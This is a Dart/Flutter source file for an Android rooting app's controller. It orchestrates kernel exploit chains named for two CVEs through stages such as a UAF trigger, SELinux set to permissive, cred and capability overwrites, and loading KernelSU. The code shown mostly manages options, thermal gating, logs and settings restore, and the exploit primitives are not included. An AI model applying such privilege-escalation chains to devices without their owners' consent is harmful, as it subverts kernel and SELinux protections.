import 'dart:async';
import 'dart:io' show IOSink;
import 'dart:convert';
import 'dart:io' show File, FileMode, FileSystemException, gzip;
import 'dart:typed_data';
import 'dart:math';

import 'package:flutter/foundation.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:crypto/crypto.dart' show md5;

import 'ksu_lkm.dart';
import 'ksu_syms.dart';
import 'ksu_version_gate.dart';
import 'version.dart';

import 'calib.dart';
import 'chain98260_env.dart';
import 'chain98260_log.dart';
import 'known_kernels.dart';
import 'shizuku.dart';
import 'x645_env.dart';

/// 参数集（对应 PRE_PIPES）
///   modern  = 新版，PRE_PIPES=512   —— 512KB 管道载体能建起来，落位约 80%
///   classic = v1.0.16 原参数，PRE_PIPES=20000 —— 预算被占满、载体必然 EPERM，落位约 62%
/// 默认 modern；classic 只用于回退对比与排障。
enum ParamSet { modern, classic }

/// 温度闸档位（真机实测：冷机 25–32°C 落位 80%/panic 7%；≥50°C 落位 42%/频繁重启）
enum TempGate {
  light('轻度', 48000, 6, 58000,
      '≥48°C 才等，最多 60s；仍 >58°C 才放弃（跑得快，热机开打风险高）'),
  normal('中等', 44000, 18, 55000,
      '≥44°C 就开始等，最多 3 分钟；仍 >55°C 放弃（推荐）'),
  strict('重度', 40000, 36, 50000,
      '≥40°C 就等，最多 6 分钟；仍 >50°C 放弃（最稳，但很慢）'),
  off('关闭', 0, 0, 0,
      '不等温：任何温度都直接开打（高温会显著降低命中率、增加 panic 与重启风险）');

  const TempGate(this.title, this.limitMc, this.tries, this.abortMc, this.desc);
  final String title;
  final int limitMc;   // 等到低于这个温度才开打
  final int tries;     // 最多等多少轮 × 10s
  final int abortMc;   // 等满后仍高于此值 ⇒ 放弃本轮
  final String desc;

  static TempGate fromIdx(int i) =>
      i >= 0 && i < TempGate.values.length ? TempGate.values[i] : TempGate.normal;
}

/// 温度闸单轮判定（纯函数结果，离线可测）：
///   · skip       —— 读数异常（0/超范围）⇒ 跳过温度闸
///   · wait       —— 高于档位上限 ⇒ 等 10s 再测
///   · passOk     —— 40°C–上限 之间：可用，打日志后开打
///   · passBest   —— 等候后降到 ≤40°C：最佳，打日志
///   · passSilent —— 首轮就 ≤40°C：本来就冷，不打日志
enum TempGateStep { skip, wait, passBest, passOk, passSilent }

/// 阶段 ID。64560 路线用前 8 个；98260 路线是全链一发（ONE_SHOT），
/// 用 `env → uaf → cap16 → ksu → verify` 这 5 个。
enum StageId {
  env,
  permissive,
  probe,
  phase1,
  phase2,
  root,
  ksu,
  verify,
  uaf,
  cap16,
}

/// 两条路线（**独立路线**，见 docs/06-cve-2026-98260-route.md）
///   · c64560：原 8 阶段链（默认，保留可切换/回退）
///   · c98260：CVE-2026-98260 ONE_SHOT 一发全链（uid0+enforce=0+cap16 → slide → kopatch →
///     finit(module.ko) → finit(kernelsu) → ksud 子命令（§177 默认 KSU_MODE=install）→ su）
enum ChainRoute { c64560, c98260 }

/// 两条路线各自对应的 CVE 编号（App 的状态监控 / 选项里直接显示这个）
const String kCve64560 = 'CVE-2026-64560';
const String kCve98260 = 'CVE-2026-98260';

extension ChainRouteInfo on ChainRoute {
  /// 该路线利用的 CVE 编号 —— 状态监控（状态条最前面那颗胶囊）上直接显示它。
  /// （不再拼「路线 98260」前缀：CVE 号本身就说明用的是哪条链路）
  String get cve => this == ChainRoute.c98260 ? kCve98260 : kCve64560;
}

const Map<StageId, String> stageTitles = {
  StageId.env: '环境检查 · 部署资产',
  StageId.permissive: '① SELinux → Permissive',
  StageId.probe: '② 候选进程捕获 cred',
  StageId.phase1: '③ 零写 cap_bset',
  StageId.phase2: '④ 指针写 cap_effective',
  StageId.root: '⑤ 加载模块 → uid=0',
  StageId.ksu: '⑥ 补丁 + 加载 KernelSU',
  StageId.verify: '⑦ su 验证 · 跳转',
};

/// 98260 路线的阶段标题（同一套 StageId，标题按路线换）
const Map<StageId, String> stageTitles98260 = {
  StageId.env: '环境检查 · 部署 98260 资产',
  StageId.uaf: '① 触发 UAF · 抢页（ONE_SHOT）',
  StageId.cap16: '② uid0 + enforce=0 + cap16 → finit(module.ko)',
  StageId.ksu: '③ 当场 slide → kopatch → finit(KernelSU) → ksud',
  StageId.verify: '④ su 验证（u:r:ksu:s0）',
};

/// 路线 → 阶段顺序
const Map<ChainRoute, List<StageId>> routeStages = {
  ChainRoute.c64560: [
    StageId.env,
    StageId.permissive,
    StageId.probe,
    StageId.phase1,
    StageId.phase2,
    StageId.root,
    StageId.ksu,
    StageId.verify,
  ],
  ChainRoute.c98260: [
    StageId.env,
    StageId.uaf,
    StageId.cap16,
    StageId.ksu,
    StageId.verify,
  ],
};

enum StageStatus { pending, running, ok, failed, skipped }

class StageState {
  final StageId id;

  /// 当前路线下的标题（切换路线时重建 stages 会换掉）
  String title;
  StageStatus status = StageStatus.pending;
  int tries = 0; // 竞态尝试次数（from stage_done）
  int hits = 0; // 命中次数
  int runs = 0; // 发起轮数
  String detail = '';

  StageState(this.id, [String? title])
      : title = title ?? stageTitles[id] ?? id.name;

  double get rate => tries == 0 ? 0 : hits / tries;
  bool get hasRate => tries > 0;
}

class RootChain extends ChangeNotifier {
  RootChain({this.route = ChainRoute.c64560}) {
    _rebuildStages();
  }

  /// 当前路线的资产数：64560 = 4 件；98260 = 9 件（§177：全部在 /data/local/tmp/rk/）
  int get assetTotal =>
      route == ChainRoute.c98260 ? k98260Assets.length : 4;

  static const String workDir = '/data/local/tmp/rk';
  final Calibration calib = Calibration();

  /// selinux 零写目标（由校准推出的直映射别名）
  String get selinuxAlias => calib.selinuxAliasHex;

  /// 当前路线：64560（原 8 阶段）或 98260（ONE_SHOT 一发全链，独立路线）
  ChainRoute route;

  /// 当前路线的阶段列表（`route` 改变时由 [_rebuildStages] 重建）
  List<StageState> stages = [];

  void _rebuildStages() {
    final ids = routeStages[route] ?? routeStages[ChainRoute.c64560]!;
    final titles =
        route == ChainRoute.c98260 ? stageTitles98260 : stageTitles;
    stages = [for (final id in ids) StageState(id, titles[id])];
  }

  final List<String> logs = [];
  final List<String> suggestions = [];

  bool running = false;

  /// 链路正在跑（任何后台轮询/检查都应据此让路）
  ///
  /// 规则：**一旦开始跑链，就不再在运行期间做任何额外探测/更新检查**
  /// （detectStatus、refreshHealth、更新检查、日志外的网络请求全部让路）。
  /// 原因见 CHANGELOG v1.0.17：3s/5s 的重型轮询会把 UAF 释放的页重新占用，直接推高 panic 率。
  bool get busy => running;
  bool shizukuOk = false;
  bool success = false; // su 验证通过（整链成功）
  bool softRebootTried = false;
  final Map<String, String> _orig = {}; // 选项改动前的系统原值快照
  bool _optApplied = false;
  String bootId = '';
  String phase = '空闲';
  String? lastError;
  final Map<String, String> health = {}; // temp/wake/mem/posix/cred/enforce
  final Map<StageId, String> skipReason = {}; // 可跳过的阶段 → 原因
  bool alreadyRooted = false; // 探测到已越狱（su 可用）
  bool assetsReady = false; // 资产已在设备上（跳过重复写入）
  // KernelSU 管理器的三项现场（环境预检就查，别等到 ⑧ 才发现没有 su）
  bool ksuAppInstalled = false;                // APK 装了没（me.weishu.kernelsu）
  bool ksuDirReady = false;                    // /data/adb/ksu 是否已初始化（模块加载后才可能出现）
  String suPath = '';                          // su 实际所在路径（空 = 都没有）
  String ksuAppVersion = '';                   // KernelSU 管理器版本（versionName，规范化后 x.y.z）
  int? ksuAppVersionCode;                      // KernelSU 管理器 versionCode（读不到为 null）
  String ksuApkPath = '';                      // 本机管理器 APK 路径（pm path；提取 libksud/libadbroot 用）
  String ksuKernelRelease = '';                // uname -r（推导 LKM 资产名）
  String ksuArch = '';                         // uname -m
  String ksuAndroidRelease = '';               // ro.build.version.release

  // ---- KernelSU LKM 模板（跟本机管理器版本走；启动即准备，就绪后才允许点开始）----
  // 见 prepareKsuTemplate / _resolveKsuTemplateForManager（lib/ksu_lkm.dart / lib/ksu_syms.dart）
  KsuTemplateState ksuTemplateState = KsuTemplateState.idle;
  String ksuTemplateStatus = '尚未检查 KernelSU 模板';
  String? ksuTemplateError;
  Uint8List? ksuTemplateBytes;
  String ksuTemplateSourceLabel = '';
  String ksuTemplateVersionLabel = '';
  String ksuTemplateAssetName = '';
  String ksuTemplateSha256 = '';
  int ksuTemplateVersionCode = 0;
  bool ksuTemplateIsUploaded = false;
  String ksuTemplateUploadName = '';
  String ksuSymsText = '';
  int ksuUndCount = 0;
  int ksuUndMissing = 0;
  bool ksuSymsOk = false;
  String ksuSymsProblem = '';

  /// 下载进度（0..1；null = 不确定，用于进度条）；仅 [KsuTemplateState.downloading] 时有意义
  double? ksuTemplateProgress;
  Future<void>? _ksuTemplateFuture;
  bool _ksuDownloading = false;
  Map<String, int>? _ksymsTableCache;
  String lastResetType = '';                   // sys.resettype：上次关机/重启类型（abnormal:AP_S_PANIC 等）
  String devState = '';                        // 一句话设备现状（用于界面）

  /// 98260 路线最近一次日志解析结果（UI / 建议用）
  C98260Report? report98260;

  /// 98260 路线本次的 TAG（cab_<TAG>.log 文件名）；结束后仍保留，方便查日志
  String tag98260 = '';

  /// 98260 运行期间实时进度的去重签名 / 实时读取告警只打一次
  String _liveSig98260 = '';
  bool _liveWarned98260 = false;
  Timer? _healthTimer;                        // 5s 主动刷新状态区
  bool _healthBusy = false;                   // 防重入

  // ---- 连点/连跑保护 ----
  // 用户实测：连点"开始"会让设备连续重启，每次 panic 重启都在重新加热；
  // 而且一轮跑完后立刻再点，命中率显著更差。所以：
  //   · 运行中按钮禁用（原有）
  //   · 一轮结束后进入冷却：成功 0s / 失败 90s / 疑似重启 180s
  DateTime? _lastEndAt;
  bool _lastRunFailed = false;
  DateTime? _lastStartAt;
  static const int _coolDownFailSec = 90;
  static const int _coolDownPanicSec = 180;

  /// 还要等多少秒才能再次点「开始」（0 = 可以点）
  int get startCooldownLeft {
    final end = _lastEndAt;
    if (end == null) return 0;
    final need = _lastRunFailed
        ? (_rebootSeenInRun ? _coolDownPanicSec : _coolDownFailSec)
        : 0;
    if (need == 0) return 0;
    final left = need - DateTime.now().difference(end).inSeconds;
    return left > 0 ? left : 0;
  }

  bool get canStart => !running && startCooldownLeft == 0;

  /// 模板是否就绪：缓存/上传的 LKM 已通过「管理器 versionCode ↔ LKM 内嵌 version」校验，
  /// 且 syms 表可用（98260 需要）
  bool get ksuTemplateReady =>
      ksuTemplateState == KsuTemplateState.ready &&
      ksuTemplateBytes != null &&
      (route != ChainRoute.c98260 || ksuSymsOk);

  /// 是否需要弹窗让用户选「从 GitHub 获取 / 本地上传 / 取消」
  /// （启动时检查到就弹；取消后再点「开始越狱」也会弹）
  bool get ksuTemplateNeedsPrompt =>
      ksuTemplateState == KsuTemplateState.missing ||
      (ksuTemplateState == KsuTemplateState.error &&
          ksuAppInstalled &&
          ksuAppVersionCode != null) ||
      (ksuTemplateState == KsuTemplateState.ready &&
          route == ChainRoute.c98260 &&
          !ksuSymsOk);

  /// 内置兜底模板（v3.3.2）是否与当前管理器版本一致（断网时可作为额外选项，不自动选）
  bool get ksuBundledTemplateSelectable =>
      ksuAppInstalled &&
      ksuAppVersion == kKsuBundledTemplateVersion &&
      ksuAppVersionCode == kKsuBundledTemplateVersionCode;

  /// 模板未就绪的原因（界面直接显示；就绪返回空串）
  String get ksuTemplateNotReadyReason {
    if (ksuTemplateState == KsuTemplateState.error) {
      return ksuTemplateError ?? ksuTemplateStatus;
    }
    if (ksuTemplateState == KsuTemplateState.missing) {
      return ksuTemplateError ?? ksuTemplateStatus;
    }
    if (ksuTemplateState == KsuTemplateState.ready) {
      if (route == ChainRoute.c98260 && !ksuSymsOk) {
        return 'LKM syms 表不可用（98260 路线需要）：'
            '${ksuSymsProblem.isEmpty ? '未知原因' : ksuSymsProblem}';
      }
      return '';
    }
    return ksuTemplateStatus;
  }

  /// 状态条小胶囊文案（如「LKM v3.3.2 / 32767 就绪」「LKM 缓存缺失」「LKM 下载中…」）
  String get ksuTemplateChipText {
    switch (ksuTemplateState) {
      case KsuTemplateState.idle:
        return 'LKM 未检查';
      case KsuTemplateState.checking:
        return 'LKM 检查中…';
      case KsuTemplateState.missing:
        return 'LKM 需获取';
      case KsuTemplateState.downloading:
        return 'LKM 下载中…';
      case KsuTemplateState.error:
        return 'LKM 未就绪';
      case KsuTemplateState.ready:
        if (ksuTemplateVersionLabel.isEmpty) return 'LKM 就绪';
        return (route == ChainRoute.c98260 && !ksuSymsOk)
            ? 'LKM syms 未就绪'
            : 'LKM $ksuTemplateVersionLabel 就绪';
    }
  }

  /// 设置页里的模板详情（多行）
  String get ksuTemplateDetailText {
    final sb = StringBuffer();
    sb.write(ksuTemplateStatus);
    if (ksuTemplateBytes != null) {
      sb.write('\n来源：${ksuTemplateSourceLabel.isEmpty ? '未知' : ksuTemplateSourceLabel}');
      if (ksuTemplateUploadName.isNotEmpty) sb.write('（$ksuTemplateUploadName）');
      if (ksuTemplateAssetName.isNotEmpty) sb.write('\n资产：$ksuTemplateAssetName');
      if (ksuTemplateSha256.isNotEmpty) {
        sb.write(' · sha256 ${ksuShortHash(ksuTemplateSha256)}');
      }
      final rows = ksuSymsText
          .split('\n')
          .where((l) => l.trim().isNotEmpty)
          .length;
      sb.write('\n符号表：UND 覆盖 ${ksuUndCount - ksuUndMissing}/$ksuUndCount · '
          '${ksuSymsOk ? '可用（$rows 行）' : '不可用：$ksuSymsProblem'}');
    }
    final err = ksuTemplateError;
    if ((ksuTemplateState == KsuTemplateState.error ||
            ksuTemplateState == KsuTemplateState.missing) &&
        err != null &&
        err.isNotEmpty &&
        !ksuTemplateStatus.contains(err)) {
      sb.write('\n$err');
    }
    return sb.toString();
  }

  /// 本轮是否检测到过重启（panic）
  bool _rebootSeenInRun = false;
  String shizukuVia = '';

  // ---- 可选项（持久化在 App 私有 SharedPreferences）----
  bool optWifiOff = false;   // 关 WiFi / 蓝牙 / 飞行模式（提高命中率，但会让 Shizuku 无线调试失效）
  bool optTap = true;        // 每轮自动点屏（防止 doze 导致命中率归零）
  bool optStayOn = true;     // 保持屏幕常亮
  bool optCleanup = true;    // 成功后清理已落盘的原生件与临时文件
  // 开打前清理后台（默认关闭）。动机：后台 App 多时 pipe 页预算被占（F_SETPIPE_SZ=EPERM）、
  // 页回收竞争变强 ⇒ 落位失败 ⇒ panic。恢复：软重启/正常重启即可，进程本来就会重建。
  bool optKillBg = false;
  /// 温度闸档位：等降温到多少度才开打 / 最多等多久 / 等满仍高于多少度就放弃本轮
  TempGate optTempGate = TempGate.normal;

  /// ★ 2026-12-01：开跑前的**就绪度检测**（默认开，可在选项里关）。
  /// 刚重启时 tracefs / kmem 事件 / 可用内存都可能没就绪，硬跑会直接把命中率打下去
  /// （MagicRoot 的 `--check` 就是这类指标：mem_avail_kb、tracefs、trigger、event、slide）。
  bool optReady = true;
  /// 就绪度等待上限（秒）；0 = 只探一次、不等待
  int optReadySec = 60;

  /// 98260 路线：「加载 KernelSU 模块」总开关（**默认开** = 现状）。
  ///
  /// 关 ⇒ 跳过整个 KSU 段（不加载 kernelsu），只做 ONE_SHOT 的 uid0 + enforce=0 + cap16；
  /// 阶段 ksu/verify 标 skipped（未启用），成功的状态是「已越狱（uid0）」。
  /// env 键 `KSU_ENABLE=0`（§177 定稿；`k98260EnvKsuEnable`）。
  bool optKsuEnable = true;

  /// 98260 路线：「启用 su」开关（= KSU 的 `su_compat` feature；**默认开**）。
  ///
  /// su 对「使用 KSU 模块」不是必需的（su 是 KSU 独立的 feature su_compat）。
  /// 关 ⇒ KernelSU 模块照常加载、其余 KSU 初始化照跑，但不启用 sucompat / 不做 su 验证；
  /// 成功状态「已越狱 + KSU 模块已加载（未启用 su）」。
  /// 下发为 §177 定稿的 `SU_ENABLE=0`（rk98260：不做 su 验证 + `ksud feature set su_compat 0`）；
  /// 开（默认）时不下发。
  bool optSuEnable = true;

  /// 启动时检查 GitHub Release 是否有新版（默认开；关掉只影响自动检查）
  bool optUpdateCheck = true;

  /// 参数集，默认新版；classic 用于回退到 v1.0.16 的参数
  ParamSet optParamSet = ParamSet.modern;

  /// 运行时把屏幕亮度压到最低。屏幕是 SoC 之外最大的热源，
  /// 真机上 1 档与中高亮差 2–3°C；跑链时屏幕内容没人看，压暗只赚不亏。
  bool optDim = true;
  static const int kDimBrightness = 1;

  /// 持久化选项（`loadOptions()`）是否已经读完。
  ///
  /// 启动时 `loadOptions()` 是异步的（走通道读 App 私有 SharedPreferences），而
  /// `detectStatus()` 可能在它之前就被调（`initState` 里 `startHealthPolling()` /
  /// `_refreshShizuku()` 都会触发）——那时各开关还是默认值，探出来的结论不可信。
  /// ⇒ 选项读完之前 `detectStatus()` 直接返回；读完后再由界面重探一次（见 main.dart `_bootOptions`）。
  bool _optionsLoaded = false;

  Future<void> loadOptions() async {
    final a = await ShizukuShell.getPref('opt.wifiOff');
    final b = await ShizukuShell.getPref('opt.tap');
    final c = await ShizukuShell.getPref('opt.stayOn');
    final d = await ShizukuShell.getPref('opt.cleanup');
    final e = await ShizukuShell.getPref('opt.updateCheck');
    if (a != null) optWifiOff = a == '1';
    if (b != null) optTap = b == '1';
    if (c != null) optStayOn = c == '1';
    if (d != null) optCleanup = d == '1';
    final e2 = await ShizukuShell.getPref('opt.killBg');
    if (e2 != null) optKillBg = e2 == '1';
    final f2 = await ShizukuShell.getPref('opt.tempGate');
    if (f2 != null) optTempGate = TempGate.fromIdx(int.tryParse(f2) ?? 1);
    final u2 = await ShizukuShell.getPref('opt.updateCheck');
    if (u2 != null) optUpdateCheck = u2 == '1';
    final h2 = await ShizukuShell.getPref('opt.paramSet');
    if (h2 != null) {
      optParamSet = (int.tryParse(h2) ?? 0) == 1 ? ParamSet.classic : ParamSet.modern;
    }
    final g2 = await ShizukuShell.getPref('opt.dim');
    if (g2 != null) optDim = g2 == '1';
    final r2 = await ShizukuShell.getPref('opt.ready');
    if (r2 != null) optReady = r2 == '1';
    final s2 = await ShizukuShell.getPref('opt.readySec');
    if (s2 != null) optReadySec = int.tryParse(s2) ?? 60;
    final k4 = await ShizukuShell.getPref('opt.ksuEnable');
    if (k4 != null) optKsuEnable = k4 == '1';
    final k5 = await ShizukuShell.getPref('opt.suEnable');
    if (k5 != null) optSuEnable = k5 == '1';
    final t2 = await ShizukuShell.getPref('opt.route');
    if (t2 != null) {
      final r = (int.tryParse(t2) ?? 0) == 1
          ? ChainRoute.c98260
          : ChainRoute.c64560;
      if (r != route) {
        route = r;
        _rebuildStages();
      }
    }
    _optionsLoaded = true;
    notifyListeners();
  }

  Future<void> setOptions({bool? wifiOff, bool? tap, bool? stayOn, bool? cleanup,
      bool? killBg, TempGate? tempGate, bool? dim, ParamSet? paramSet,
      bool? updateCheck, bool? ready, int? readySec, bool? ksuEnable,
      bool? suEnable, ChainRoute? route}) async {
    if (wifiOff != null) {
      optWifiOff = wifiOff;
      await ShizukuShell.setPref('opt.wifiOff', wifiOff ? '1' : '0');
    }
    if (tap != null) {
      optTap = tap;
      await ShizukuShell.setPref('opt.tap', tap ? '1' : '0');
    }
    if (stayOn != null) {
      optStayOn = stayOn;
      await ShizukuShell.setPref('opt.stayOn', stayOn ? '1' : '0');
    }
    if (killBg != null) {
      optKillBg = killBg;
      await ShizukuShell.setPref('opt.killBg', killBg ? '1' : '0');
    }
    if (cleanup != null) {
      optCleanup = cleanup;
      await ShizukuShell.setPref('opt.cleanup', cleanup ? '1' : '0');
    }
    if (ready != null) {
      optReady = ready;
      await ShizukuShell.setPref('opt.ready', ready ? '1' : '0');
    }
    if (readySec != null) {
      optReadySec = readySec;
      await ShizukuShell.setPref('opt.readySec', '$readySec');
    }
    if (ksuEnable != null) {
      optKsuEnable = ksuEnable;
      await ShizukuShell.setPref('opt.ksuEnable', ksuEnable ? '1' : '0');
    }
    if (suEnable != null) {
      optSuEnable = suEnable;
      await ShizukuShell.setPref('opt.suEnable', suEnable ? '1' : '0');
    }
    if (tempGate != null) {
      optTempGate = tempGate;
      await ShizukuShell.setPref('opt.tempGate', '${tempGate.index}');
    }
    if (updateCheck != null) {
      optUpdateCheck = updateCheck;
      await ShizukuShell.setPref('opt.updateCheck', updateCheck ? '1' : '0');
    }
    if (paramSet != null) {
      optParamSet = paramSet;
      await ShizukuShell.setPref('opt.paramSet',
          paramSet == ParamSet.classic ? '1' : '0');
    }
    if (dim != null) {
      optDim = dim;
      await ShizukuShell.setPref('opt.dim', dim ? '1' : '0');
    }
    if (route != null && route != this.route) {
      this.route = route;
      _rebuildStages();
      await ShizukuShell.setPref(
          'opt.route', route == ChainRoute.c98260 ? '1' : '0');
    }
    _advice();
    notifyListeners();
  }

  /// 记录被选项影响的系统设置原值（只记第一次，避免把自己改过的值当原值）
  Future<void> _snapshotOptions() async {
    if (_optApplied) return;
    final r = await ShizukuShell.run(
        r'echo T=$(settings get system screen_off_timeout);'
        r'echo S=$(settings get global stay_on_while_plugged_in);'
        r'echo A=$(settings get global airplane_mode_on);'
        r'echo W=$(settings get global wifi_on);'
        r'echo B=$(settings get global bluetooth_on);'
        r'echo L=$(settings get system screen_brightness);'
        r'echo M=$(settings get system screen_brightness_mode)');
    for (final line in r.out.split('\n')) {
      final i = line.indexOf('=');
      if (i <= 0) continue;
      final k = line.substring(0, i).trim();
      final v = line.substring(i + 1).trim();
      if ('TSAWBLM'.contains(k) && v.isNotEmpty && v != 'null') _orig[k] = v;
    }
    _optApplied = true;
    String g(String k) => _orig[k] ?? '(未记录)';
    _log('[env] 已记录原设置：屏幕超时=${g('T')} 常亮=${g('S')} '
        '飞行=${g('A')} wifi=${g('W')} bt=${g('B')}');

    // ★ 落盘：panic 重启后进程的内存全没了，只有写盘才能在下一次开机时还原设置。
    //   （用户踩过：一次 panic 之后屏幕超时/常亮/飞行就一直停在工具改过的值）
    final body = _orig.entries.map((e) => '${e.key}=${e.value}').join('\n');
    final b64 = base64Encode(utf8.encode(body));
    await ShizukuShell.run('echo $b64 | base64 -d > $_optSnapPath 2>/dev/null');
    _log('[env] 原设置已落盘：$_optSnapPath（panic 后下次开 App/开跑会自动还原）');
  }

  /// 选项快照文件（shell 可写；App 私有目录重启后还在，但 panic 后没法自动执行恢复）
  String get _optSnapPath => '$workDir/opt_snapshot.txt';

  /// 上次运行没走到「恢复」就结束（panic / 被杀 / 用户强退）⇒ 开机后自动按记录还原
  bool _leftoverChecked = false;
  String _loggedDevState = '';
  String _loggedResetType = '';
  String _loggedSkip = '';

  Future<void> restoreLeftoverOptions() async {
    if (_leftoverChecked) return;
    _leftoverChecked = true;
    try {
      final r = await ShizukuShell.run('cat $_optSnapPath 2>/dev/null');
      final txt = r.out.trim();
      if (txt.isEmpty) return;
      for (final line in txt.split('\n')) {
        final i = line.indexOf('=');
        if (i <= 0) continue;
        final k = line.substring(0, i).trim();
        final v = line.substring(i + 1).trim();
        if ('TSAWBLM'.contains(k) && v.isNotEmpty && v != 'null') _orig[k] = v;
      }
      if (_orig.isEmpty) return;
      _log('[opt] 发现上次运行遗留的设置快照（很可能是 panic 重启），正在按记录还原：'
          '${_orig.entries.map((e) => '${e.key}=${e.value}').join(' ')}');
      _optApplied = true;
      await restoreOptions(all: true);
    } catch (_) {}
  }

  /// 立刻关掉"屏幕常亮"（手动按钮用）
  ///
  /// 场景：用户在开发者选项里自己开过「保持唤醒 / Stay awake」，
  /// 或跑完链后想马上恢复正常休眠，不想等下一轮 restore。
  /// 做两件事：`svc power stayon false` + 把屏幕超时恢复成运行前的值（没记录就 30s）。
  Future<void> disableStayOnNow() async {
    final t = _orig['T'];
    final timeout = (t != null && t != 'null') ? t : '30000';
    final r = await ShizukuShell.run(
        'svc power stayon false; '
        'settings put system screen_off_timeout $timeout; '
        'echo STAY=\$(settings get global stay_on_while_plugged_in); '
        'echo TO=\$(settings get system screen_off_timeout)');
    _log('[opt] 已手动关闭常亮：$timeout ms'
        '${r.out.trim().isEmpty ? "" : "（${r.out.trim().replaceAll("\n", " ")}）"}');
    notifyListeners();
  }

  /// 把选项改动过的系统设置恢复到运行前的状态
  Future<void> restoreOptions({bool all = false}) async {
    if (!_optApplied) {
      _log('[opt] 还没有记录运行前的原值（本次启动没跑过），无需恢复；'
          '若只想关常亮，用「现在关闭常亮」按钮');
      return;
    }
    final b = StringBuffer();
    // 注意：这里不再判断 optStayOn —— 只要快照里记过，就按原值恢复。
    // （原来写成 `if (optStayOn && ...)`，用户中途关掉开关后反而恢复不了）
    // ★ 顺序很重要：先恢复 stay_on_while_plugged_in（开发者选项里的"保持唤醒"，
    //   用户很难手动改回来），再恢复屏幕超时。
    final t = _orig['T'];
    final s0 = _orig['S'];
    if (s0 != null && s0 != 'null') {
      b.write('settings put global stay_on_while_plugged_in $s0; ');
    }
    if (t != null && t != 'null') {
      b.write('settings put system screen_off_timeout $t; ');
    }
    if (s0 == null || s0 == 'null' || s0 == '0') {
      b.write('svc power stayon false; ');
    }
    final l = _orig['L'];
    final m = _orig['M'];
    if (m != null && m != 'null') {
      b.write('settings put system screen_brightness_mode $m; ');
    } else if (optDim) {
      // 快照缺失（首次运行就 panic / 读取失败）时也必须把**自动亮度**恢复回来：
      // 压暗时我们写了 mode=0（关掉自动亮度），不恢复就等于永久改成手动。
      b.write('settings put system screen_brightness_mode 1; ');
    }
    if (l != null && l != 'null') {
      b.write('settings put system screen_brightness $l; ');
    }
    if (all || optWifiOff) {
      final a = _orig['A'];
      if (a != null) {
        b.write('settings put global airplane_mode_on $a; ');
        b.write(
            'am broadcast -a android.intent.action.AIRPLANE_MODE --ez state '
            '${a == '1' ? 'true' : 'false'} >/dev/null 2>&1; ');
      }
      // WiFi/蓝牙不再单独恢复：关掉飞行模式后系统会按自身策略恢复射频，
      // 强行 svc wifi/bluetooth 反而可能与飞行模式状态机冲突。
    }
    if (b.isEmpty) return;
    b.write('true');
    final r = await ShizukuShell.run(b.toString());
    await ShizukuShell.run('rm -f $_optSnapPath');
    _log('[env] 已恢复原设置（屏幕超时/常亮/亮度/飞行模式）rc=${r.code}');
    _optApplied = false;
  }

  /// 开局前按开关拼命令（不再强制关 WiFi）
  String _prepCmd() {
    // 首次应用前先记录原值（异步，不阻塞；快照失败就跳过恢复）
    if (!_optApplied) {
      // ignore: discarded_futures
      _snapshotOptions();
    }
    final b = StringBuffer();
    if (optTap) b.write('input keyevent 224; input tap 540 1200; ');
    if (optStayOn) {
      b.write(
          'svc power stayon true; settings put system screen_off_timeout 1800000; ');
    }
    if (optDim) {
      b.write('settings put system screen_brightness_mode 0; '
          'settings put system screen_brightness $kDimBrightness; ');
    }
    if (optWifiOff) {
      // 只开飞行模式：WiFi/蓝牙由系统在切换飞行模式时自行关闭，
      // 不再单独 `svc wifi/bluetooth disable`（多此一举，且会和系统的飞行模式状态机打架）。
      b.write('settings put global airplane_mode_on 1; '
          'am broadcast -a android.intent.action.AIRPLANE_MODE --ez state true >/dev/null 2>&1; ');
    }
    b.write('true');
    return b.toString();
  }

  Map<StageId, StageState> get _byId => {for (final s in stages) s.id: s};

  bool _stop = false;
  Timer? _heartbeat;

  static const Map<StageId, String> _prefKey = {
    StageId.permissive: 's0',
    StageId.phase1: 'p1',
    StageId.phase2: 'p2',
  };

  // ---------------------------------------------------------------- 日志

  File? _logFile;
  final StringBuffer _pending = StringBuffer();
  Timer? _flushTimer;

  /// 日志同时写盘（App 私有目录），这样设备 panic 重启后还能看到上次运行过程
  Future<void> initLogFile() async {
    final dir = await ShizukuShell.filesDir();
    if (dir.isEmpty) return;
    _logFile = File('$dir/app.log');
    try {
      if (await _logFile!.exists() && await _logFile!.length() > 512 * 1024) {
        await _logFile!.delete();
      }
    } catch (_) {}
  }

  /// 校准弹窗用：走统一日志管道（批量化落盘 + 800 行裁剪）
  void addLogFromCalib(String l) => _log('[calib] $l');

  /// 其它界面（更新检查等）写日志：同样走统一管道（批量化落盘 + 800 行裁剪）
  void addLog(String l) => _log(l);

  void _flushLog() {
    final f = _logFile;
    if (f == null || _pending.isEmpty) return;
    final text = _pending.toString();
    _pending.clear();
    try {
      f.writeAsStringSync(text, mode: FileMode.append, flush: false);
    } catch (_) {}
  }

  /// 把缓存刷盘（阶段结束 / App 退到后台时调用）
  void flushLog() {
    _flushTimer?.cancel();
    _flushTimer = null;
    _flushLog();
  }

  /// 读取上次运行的日志（重启后查看用）
  Future<List<String>> loadPrevLog() async {
    if (_logFile == null) await initLogFile();
    final f = _logFile;
    if (f == null) return const [];
    try {
      if (!await f.exists()) return const [];
      final text = await f.readAsString();
      final lines = text.split('\n').where((e) => e.trim().isNotEmpty).toList();
      if (lines.length <= 300) return lines;
      return lines.sublist(lines.length - 300);
    } catch (_) {
      return const [];
    }
  }

  /// 去掉控制字符 / 私用区 / 代理区：底层的原生输出里混着二进制时，
  /// Flutter 渲染不出来会变成一排 ▯（历史日志里出现过整屏方块）。
  static String _san(String s) {
    final sb = StringBuffer();
    for (final r in s.runes) {
      if (r == 0x0a) continue; // 行内不应有换行
      if (r < 0x20 || r == 0x7f) continue;
      if (r >= 0xD800 && r <= 0xDFFF) continue;
      if (r >= 0xE000 && r <= 0xF8FF) continue;
      if (r == 0xFFFD) continue;
      sb.writeCharCode(r);
    }
    return sb.toString();
  }

  void _log(String s) {
    if (s.isEmpty) return;
    final lines = s.split('\n');
    final buf = StringBuffer();
    for (final raw in lines) {
      final clean = _san(raw).trimRight();
      if (clean.trim().isEmpty) continue;
      final t = clean.length > 400 ? '${clean.substring(0, 400)}…' : clean;
      logs.add(t);
      buf.writeln(t);
    }
    if (logs.length > 800) logs.removeRange(0, logs.length - 800);
    final f = _logFile;
    if (f != null && buf.isNotEmpty) {
      _pending.write(buf);
      _flushTimer ??= Timer(const Duration(milliseconds: 250), () {
        _flushTimer = null;
        _flushLog();
      });
    }
    notifyListeners();
  }

  void _stage(StageId id, StageStatus st, {String? detail}) {
    final s = _byId[id];
